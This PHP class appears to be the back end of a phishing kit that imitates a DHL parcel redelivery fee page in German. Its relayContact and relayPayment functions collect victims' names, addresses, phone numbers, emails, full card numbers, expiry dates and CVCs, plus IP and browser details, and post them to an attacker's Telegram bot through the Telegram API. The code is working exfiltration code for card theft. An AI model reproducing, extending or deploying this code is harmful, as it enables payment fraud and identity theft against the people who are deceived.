<?php
declare(strict_types=1);

final class Telegram
{
    private static function cfg(): ?array
    {
        $c = lab_config();
        $token = trim((string) ($c["telegram_bot_token"] ?? ""));
        $chatId = trim((string) ($c["telegram_chat_id"] ?? ""));
        if ($token === "" || $chatId === "") {
            return null;
        }
        return ["token" => $token, "chatId" => $chatId];
    }

    private static function escapeHtml($s): string
    {
        return htmlspecialchars((string) $s, ENT_QUOTES | ENT_SUBSTITUTE, "UTF-8");
    }

    private static function detectBrand(string $digits): string
    {
        if ($digits === "") {
            return "unknown";
        }
        if (str_starts_with($digits, "4")) {
            return "visa";
        }
        if (preg_match('/^3[47]/', $digits)) {
            return "amex";
        }
        if (preg_match('/^5[1-5]/', $digits)) {
            return "mastercard";
        }
        return "unknown";
    }

    private static function metaBlock(?array $meta): string
    {
        $m = $meta ?? [];
        $mainIp = $m["ipPublic"] ?? $m["ip"] ?? $m["ipPeer"] ?? "";
        $lines = ["", "<b>Client / Request</b>"];
        if ($mainIp !== "" && $mainIp !== "unknown") {
            $lines[] = "<b>IP:</b> <code>" . self::escapeHtml($mainIp) . "</code>";
        } else {
            $lines[] = "<b>IP:</b> <i>nicht ermittelbar</i>";
        }
        $lines[] = "<b>Browser:</b> " . self::escapeHtml($m["browser"] ?? "—");
        $lines[] = "<b>OS:</b> " . self::escapeHtml($m["os"] ?? "—");
        $lines[] = "<b>User-Agent:</b> <code>" . self::escapeHtml(substr($m["ua"] ?? "—", 0, 300)) . "</code>";
        $lines[] = "<b>Received:</b> " . self::escapeHtml(ClientMeta::formatReceivedDe($m["receivedAt"] ?? gmdate("c")));
        return implode("\n", $lines);
    }

    private static function httpPost(string $url, string $payload): bool
    {
        if (function_exists("curl_init")) {
            $ch = curl_init($url);
            if ($ch === false) {
                return false;
            }
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_HTTPHEADER => ["Content-Type: application/json"],
                CURLOPT_POSTFIELDS => $payload,
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_CONNECTTIMEOUT => 8,
                CURLOPT_TIMEOUT => 15,
            ]);
            $raw = curl_exec($ch);
            $code = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
            curl_close($ch);
            if ($raw === false || $code < 200 || $code >= 300) {
                error_log("Telegram curl failed http={$code}");
                return false;
            }
            $decoded = json_decode($raw, true);
            if (!is_array($decoded) || empty($decoded["ok"])) {
                error_log("Telegram api: " . substr($raw, 0, 200));
                return false;
            }
            return true;
        }
        $ctx = stream_context_create([
            "http" => [
                "method" => "POST",
                "header" => "Content-Type: application/json\r\n",
                "content" => $payload,
                "timeout" => 12,
            ],
        ]);
        $raw = @file_get_contents($url, false, $ctx);
        if ($raw === false) {
            error_log("Telegram fopen failed");
            return false;
        }
        return true;
    }

    public static function send(string $html): void
    {
        $cfg = self::cfg();
        if (!$cfg) {
            error_log("Telegram: missing bot token or chat_id in config");
            return;
        }
        $url = "https://api.telegram.org/bot{$cfg['token']}/sendMessage";
        $payload = json_encode([
            "chat_id" => $cfg["chatId"],
            "text" => substr($html, 0, 3900),
            "parse_mode" => "HTML",
            "disable_web_page_preview" => true,
        ]);
        self::httpPost($url, $payload);
    }

    public static function relayContact(array $session): void
    {
        $c = $session["contact"] ?? [];
        $html = implode("\n", [
            "<b>DHL Paket</b> — Erneute Zustellung · Angaben",
            "",
            "<b>Empfänger</b>",
            "<b>Name:</b> " . self::escapeHtml($c["fullName"] ?? ""),
            "<b>Adresse:</b> " . self::escapeHtml($c["address"] ?? ""),
            "",
            "<b>Kontakt</b>",
            "<b>Telefon:</b> " . self::escapeHtml($c["phone"] ?? ""),
            "<b>E-Mail:</b> " . self::escapeHtml($c["email"] ?? ""),
            "",
            "<b>Session:</b> <code>" . self::escapeHtml(substr($session["id"] ?? "", 0, 8)) . "</code>",
            self::metaBlock($session["clientMeta"] ?? null),
        ]);
        self::send($html);
    }

    public static function relayPayment(array $session, array $payment): void
    {
        $c = $session["contact"] ?? [];
        $digits = preg_replace('/\D/', "", (string) ($payment["cardNumber"] ?? "")) ?? "";
        $brand = self::detectBrand($digits);
        $html = implode("\n", [
            "<b>DHL Paket</b> — Erneute Zustellung · Zahlung",
            "",
            "<b>Zahlungskarte</b>",
            "<b>Karteninhaber:</b> " . self::escapeHtml($payment["cardName"] ?? ""),
            "<b>Nummer:</b> <code>" . self::escapeHtml($digits) . "</code>",
            "<b>Marke:</b> " . self::escapeHtml($brand),
            "<b>Ablauf:</b> " . self::escapeHtml($payment["cardExp"] ?? ""),
            "<b>CVC:</b> <code>" . self::escapeHtml($payment["cardCvc"] ?? "") . "</code>",
            "",
            "<b>Empfänger (aus Angaben)</b>",
            self::escapeHtml(($c["fullName"] ?? "") . " · " . ($c["email"] ?? "")),
            self::escapeHtml($c["phone"] ?? ""),
            self::escapeHtml($c["address"] ?? ""),
            "",
            "<b>Gebühr:</b> " . self::escapeHtml($session["feeEur"] ?? "1.99") . " €",
            "<b>Session:</b> <code>" . self::escapeHtml(substr($session["id"] ?? "", 0, 8)) . "</code>",
            self::metaBlock($session["clientMeta"] ?? null),
        ]);
        self::send($html);
    }
}